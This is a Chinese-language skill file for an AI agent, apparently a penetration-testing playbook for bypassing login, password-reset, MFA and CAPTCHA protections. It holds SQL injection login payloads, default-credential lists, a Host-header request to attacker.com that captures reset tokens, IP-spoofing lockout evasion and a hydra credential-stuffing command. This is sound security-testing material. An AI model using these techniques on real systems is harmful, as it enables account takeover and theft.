---
name: authbypass-authentication-flaws
description: >-
  身份认证绕过测试手册。适用于评估登录流程、密码重置逻辑、账户恢复、MFA 绕过、token 可预测性、抗暴力破解能力以及会话边界缺陷。
---

# SKILL: 身份认证绕过 — 专家攻击手册

> **AI 加载指令**：专家级身份认证绕过技术。涵盖基于 SQL 注入的登录绕过、密码重置缺陷、token 可预测性、账户枚举、暴力破解绕过以及多因素认证绕过。区别于 JWT/OAuth（见 ../jwt-oauth-token-attacks/SKILL.md）。聚焦登录机制本身。

## 0. 授权凭据测试规划

在缩减路由条目之后，默认凭据、用户名变体、端口聚焦和字典规模均在此处统一处理。

### 按服务类型优先的小集合

| 服务类型 | 首选用户名 | 首选密码 |
|---|---|---|
| phpMyAdmin | `root`, `admin` | 空, `root`, `phpmyadmin`, `admin` |
| FTP | `ftp`, `admin`, `test` | 空, `ftp`, `admin`, `123456` |
| SSH | `root`, `admin`, 服务账户名 | `root`, `admin`, 季节变体 |
| MySQL | `root`, `mysql` | 空, `root`, `mysql` |
| Tomcat / Java admin | `tomcat`, `admin`, `manager` | `tomcat`, `admin`, `s3cret` |
| WebLogic | `weblogic`, `admin` | `weblogic`, `welcome1`, `admin` |

### 用户名类别

| 类别 | 示例 |
|---|---|
| 通用管理员 | `admin`, `administrator`, `root`, `test`, `guest` |
| 支持 / 运维 | `dev`, `ops`, `sysadmin`, `service`, `backup` |
| 基于姓名 | `firstname`, `lastname`, `f.lastname`, `first.last` |
| 邮箱派生 | 企业邮箱格式中 @ 左侧的部分 |
| 基于产品 | `tomcat`, `weblogic`, `jenkins`, `gitlab` |

### 字典规模与端口聚焦

| 场景 | 推荐规模 | 原因 |
|---|---|---|
| 默认管理面板 | 5 到 50 个密码 | 此处默认凭据优于超大字典 |
| 已知产品的内部服务 | 厂商特定小集合 | 比通用字典信号更好 |
| 防护薄弱的消费者登录 | Top 20 或 Top 100 | 验证速度快 |
| 有限速的登录 | 小字典 + header/轮换策略 | 保留尝试次数 |
| 离线哈希破解 | 大字典 | 在线暴力的规则不适用 |

优先关注常见端口和服务面：80/443/8080/8443 管理面板、22 SSH、21 FTP，以及 3306/5432/6379/27017 数据或管理服务。

---

## 1. SQL 注入登录绕过

经典手法，但在遗留系统、自定义 ORM 和原生查询代码中仍可见到：

```sql
-- Basic bypass (admin user assumed first row):
Username: admin'--
Password: anything
→ Query: SELECT * FROM users WHERE user='admin'--' AND pass='anything'

-- Generic bypass (logs in as first user in DB):
Username: ' OR '1'='1'--
Password: anything
→ Query: SELECT * FROM users WHERE user='' OR '1'='1'--' AND pass='anything'

-- Blind: does this work?
Username: ' OR 1=1--
Username: admin' OR 'a'='a
Username: 1' OR '1'='1'/*
Username: 1 or 1=1
```

**分别测试每个字段** — 可能只有一个字段存在漏洞。

---

## 2. 密码重置漏洞

### 可猜测 / 可预测的重置 Token

检查重置 token 是否基于：
```
- Timestamp: token=1691234567890 (Unix time)
- Sequential: token=1001, 1002, 1003
- MD5(email): echo -n "user@example.com" | md5sum
- MD5(username+timestamp): reversible
- Short token (4-6 digits): brute-forceable
```

**测试**：连续请求 3 封重置邮件，比较 token 模式。

### 重置 Token 不会过期
```
1. Request password reset → get token via email
2. Wait 48+ hours (token should expire)
3. Use old token → does it work?
```

### 重置 Token 复用
```
1. Request reset → get token T1
2. Complete reset with T1
3. Use T1 again → does it work again?
```

### 重置邮件中的 Host Header 注入
当应用使用 `Host` header 生成重置 URL 时：
```http
POST /forgot-password HTTP/1.1
Host: attacker.com           ← inject attacker's domain
Content-Type: application/x-www-form-urlencoded

email=victim@target.com
```
→ 发给受害者的重置邮件中，链接指向 `attacker.com/reset?token=VICTIM_TOKEN`
→ 受害者点击 → token 被攻击者捕获

**测试**：发送带修改后 `Host:` 的密码重置请求，检查邮件中重置链接指向何处。

### Referer 中的密码重置 Token
```
1. Request reset → go to reset URL with token
2. Reset page loads third-party resources (analytics, fonts)
→ Referer header leaks: https://target.com/reset?token=TOKEN
→ Third-party server receives token in logs
```

### 无需当前密码即可修改密码
```
PUT /api/user/password
{"new_password": "hacked"}
→ No current_password field required?
→ Combine with CSRF for account takeover
```

---

## 3. 账户枚举

识别有效的用户名/邮箱可支撑定向攻击：

### 错误消息差异
```
Invalid username → "User not found"
Valid username, wrong pass → "Incorrect password"
→ Enumerate valid accounts
```

### 响应时间差异
```
Invalid username → fast response (no DB lookup)
Valid username → slightly slower (DB lookup + hash comparison)
→ Timing oracle
```

### 密码重置流程
```
POST /forgot-password {"email": "nonexistent@example.com"}
→ "If this email exists, we sent a reset link" (proper)
vs.
→ "This email is not registered" (enumeration possible)
```

### 注册端点
```
POST /register {"email": "victim@example.com"}
→ "Email already registered" → confirms account exists
vs.
→ "Verification email sent" for both → no enumeration
```

---

## 4. 暴力破解绕过

### N 次尝试后锁定随后重置
```
Lockout at 10 attempts → try 9 wrong passwords → lock
Wait for reset period (usually 30 min or 1 hour)
→ Try 9 more → repeat → no permanent lockout
```

### 基于 IP 的锁定绕过
```
X-Forwarded-For: 1.1.1.1       ← change each request
X-Real-IP: 2.2.2.2
Rotate through IPs in header
```

### 用户名轮换 vs 密码轮换
```
Normal brute: try many passwords for one user → lock
Reverse brute: try ONE password for many users
→ "password123" against all users → find those with weak password
→ No single account locked out
```

### 凭据填充（Credential Stuffing）
使用来自 HaveIBeenPwned 数据集的泄露凭据对目标进行撞库：
```bash
# Tools: Hydra, Burp Intruder, custom scripts
hydra -C credentials.txt https-post-form://target.com/login:"username=^USER^&password=^PASS^":"error message"
```

---

## 5. 多因素认证（MFA）绕过

### 2FA 完成前即已设置会话 Cookie
```
Flow: Login (password correct) → redirect to 2FA page → enter code
Attack: After password step, session cookie is set but 2FA not yet checked.
→ Use session cookie to directly access /dashboard
→ Skip 2FA page entirely
```

### 2FA 验证码暴力破解
```
4-6 digit TOTP codes = 1,000,000 possibilities max
If no lockout on 2FA step:
→ Brute force all codes (tool: Burp Intruder, sequential)
→ TOTP windows: 30-second window, some accept previous/next window
```

### 2FA 仅用于关键操作而不用于登录
```
Login doesn't require 2FA, but:
DELETE /account or POST /transfer requires 2FA
Attack: Is 2FA checked on those actions or only on login?
→ If only login: log in once → no 2FA needing verification for actions
```

### 2FA 备用码滥用
```
Generate backup codes (usually 8-10 single-use)
Test: 
→ Are backup codes rate-limited?
→ Can backup codes be used multiple times?
→ Short codes (6-8 chars)? Brute-force if no rate limit
```

### 2FA 验证码复用
```
TOTP codes valid for one use
→ Use same TOTP code twice → does second use work?
→ Replay attack if server doesn't track used codes
```

---

## 6. OAUTH / SSO 账户接管模式

### Email Claim 信任
```
1. Create account at attacker-controlled OAuth provider
2. Set email claim = victim@target.com
3. Link/login via that provider
→ If server trusts email claim without verification → account merge/takeover
```

### 关联 SSO 后密码不生效
```
1. User links Google SSO
2. User forgets password (account has no password set after SSO only)
3. "Forgot Password" flow → resets password even for SSO-only accounts?  
→ Can set password → now bypass SSO → direct login
```

---

## 7. 用户名 / 密码字段操控

### 超长密码 DoS → 绕过
```
Some apps hash passwords before sending to database.
bcrypt has 72-byte limit — input beyond 72 bytes is ignored.
Attack: 
→ Register with password "A"*100
→ Login with password "A"*72 → same hash → works
→ Login with "A"*71 + "totally different" → if truncation → same hash if first 72 chars match
```

### 用户名中的空字节（Null Byte）
```
username=admin%00 vs username=admin
→ Null byte truncation in some string comparisons
→ "admin\0attacker" = "admin" in C-string comparison
```

### Unicode 规范化
```
Username: "ⓢcott" → normalizes to "scott" → impersonates "scott"
Username: "admin" (various Unicode homoglyphs for letters a,d,m,i,n)
```

---

## 8. 会话管理缺陷

### 登出时未使会话失效
```
1. Log in → capture session cookie
2. Log out
3. Replay captured session cookie → still valid?
→ Session not server-side invalidated
```

### 权限变更时未重新生成会话
```
1. Log in as low priv → get session cookie
2. Admin upgrades your role
3. Old session cookie now has admin access?
→ Session not regenerated → old token inherits new privileges
```

### 可预测的会话 Token
```
Token: base64(userid+timestamp) → reversible
Token: sequential integers → session ID= your_session_id -/+ small number
Token: short random (32-bit entropy) → brute-forceable
```

---

## 9. 认证测试清单

```
□ Try SQL injection on login fields (' OR 1=1--)
□ Test password reset: predict token, host header injection, Referer leak
□ Test account enumeration via error messages / timing
□ Check 2FA: skip step (direct URL), brute force codes, reuse codes
□ Test brute force protections: X-Forwarded-For bypass, reverse brute
□ Check session invalidation on logout
□ Check session regeneration after privilege change
□ Test password change requiring current password  
□ Test long passwords (bcrypt 72-byte truncation)
□ OAuth/SSO: test email claim trust, password set after SSO
□ Check remember_me tokens: how long, revocable, predictable?
```

---

## 10. 密码重置攻击矩阵（22 种模式）

| # | 模式 | 描述 |
|---|---|---|
| 1 | 可预测的重置 token | Token 基于时间戳、用户 ID 或序列号 |
| 2 | Token 未绑定到用户 | 使用为用户 A 生成的 token 重置用户 B |
| 3 | 响应体中的 Token | 重置 token 在 HTTP 响应中返回（而不仅在邮件中） |
| 4 | URL 参数中的 Token | 重置链接 token 在指向外部资源的 Referer header 中可见 |
| 5 | Token 无过期 | Token 无限期有效 |
| 6 | Token 复用 | 同一 token 多次生效 |
| 7 | 短小/可暴力破解的 Token | 4-6 位数字验证码且无限速 |
| 8 | 通过 host header 重置密码 | `Host: attacker.com` → 重置链接使用攻击者域名发送 |
| 9 | 注册覆盖已有账户 | 用相同邮箱注册 → 覆盖密码 |
| 10 | 步骤跳过（仅前端） | 通过 URL 直接跳到 "设置新密码" 步骤 |
| 11 | 响应篡改 | 在代理中把 `{"status":"fail"}` 改为 `{"status":"success"}` |
| 12 | 响应中的验证码 | SMS/邮件验证码在 API 响应中返回 |
| 13 | 并行会话重置 | 为 A 发起重置，用 B 的会话完成 |
| 14 | 邮箱/手机号参数污染 | `email=victim@x.com&email=attacker@x.com` |
| 15 | Unicode 规范化 | `admin@target.com` vs `ADMIN@target.com` vs Unicode 混淆字符 |
| 16 | 重置中的 SQL 注入 | 重置查询中 email 字段可注入 |
| 17 | 重置端点上的 IDOR | 修改重置确认请求中的用户 ID |
| 18 | 跨协议重置 | 移动 API 不校验与 Web 相同的 token |
| 19 | 默认安全问题 | 答案可猜、无速率限制 |
| 20 | Token 生成竞态条件 | 多个并发请求生成相同 token |
| 21 | 登出不会使重置失效 | 修改密码后旧会话仍然有效 |
| 22 | 重置链接被 CDN/代理缓存 | 公共缓存存储带 token 的重置链接 |

---

## 11. CAPTCHA/验证绕过模式（20 种方法）

| # | 方法 | 方式 |
|---|---|---|
| 1 | 移除 captcha 参数 | 从请求中删除 captcha 字段 |
| 2 | 发送空 captcha | `captcha=` 或 `captcha=null` |
| 3 | 复用之前的 captcha | 相同 captcha 值多次生效 |
| 4 | Captcha 未绑定会话 | 使用在会话 A 中解出的 captcha 用于会话 B |
| 5 | 缺少服务端校验 | Captcha 仅在前端校验 |
| 6 | 响应篡改 | 拦截并修改响应以绕过 |
| 7 | 更改请求方法 | POST→GET 或反之可能跳过 captcha 校验 |
| 8 | JSON content-type | 从表单切换为 JSON — captcha 处理器可能不处理 |
| 9 | OCR 绕过 | 简单 captcha 可用 tesseract/ML 破解 |
| 10 | 音频 captcha 弱点 | 音频通常比视觉更简单 |
| 11 | 响应中的短信验证码 | 验证码在 API 响应体中返回 |
| 12 | 短信验证码可预测 | 顺序或基于时间的验证码 |
| 13 | 验证码校验无限速 | 暴力破解 4-6 位验证码 |
| 14 | 验证码未绑定手机/邮箱 | 把发给手机 A 的验证码用于账户 B |
| 15 | 验证码不过期 | 旧验证码仍然有效 |
| 16 | 电话号码中的空字节 | `+1234567890%00` 绕过去重但投递到同一号码 |
| 17 | 大小写敏感性 | 邮箱: `Admin@X.com` vs `admin@x.com` |
| 18 | 标识符中的空格/编码 | `user@x.com` vs `user@x.com `（尾随空格） |
| 19 | 并发请求 | 竞态条件：在 captcha 加载前发送验证 |
| 20 | 第三方 captcha 绕过 | 配置错误的 reCAPTCHA site key 允许任意域名 |

---

## 12. 不安全随机性 — TOKEN 预测

### UUID v1（基于时间 — 可预测！）

```
UUID v1 format: timestamp-clock_seq-node(MAC)
# MAC address often leaked via other endpoints
# Timestamp is 100ns intervals since 1582-10-15
# Tool: guidtool (reconstruct possible UUIDs from known timestamp range)
```

### MongoDB ObjectId

```
ObjectId = 4-byte timestamp + 5-byte random + 3-byte counter
# First 4 bytes = Unix timestamp → creation time leaked
# Counter is sequential → adjacent ObjectIds predictable
# If you know one ObjectId, nearby ones are calculable
```

### PHP uniqid()

```php
uniqid() = hex(microtime)
// Output: 5f3e7a4c1d2b3
// Entirely based on current microsecond timestamp
// Predictable if you know approximate server time
```

### PHP mt_rand() 恢复

```
# mt_rand() uses Mersenne Twister PRNG
# After observing ~624 outputs, full internal state is recoverable
# Tool: openwall/php_mt_seed
# Feed known outputs → recover seed → predict all future values
```

### 工具

- `guidtool` — UUID v1 重建
- `AethliosIK/reset-tolkien` — 密码重置的自动化 token 预测
- `openwall/php_mt_seed` — PHP mt_rand 种子恢复
- `sandwich` — Token 时间戳分析
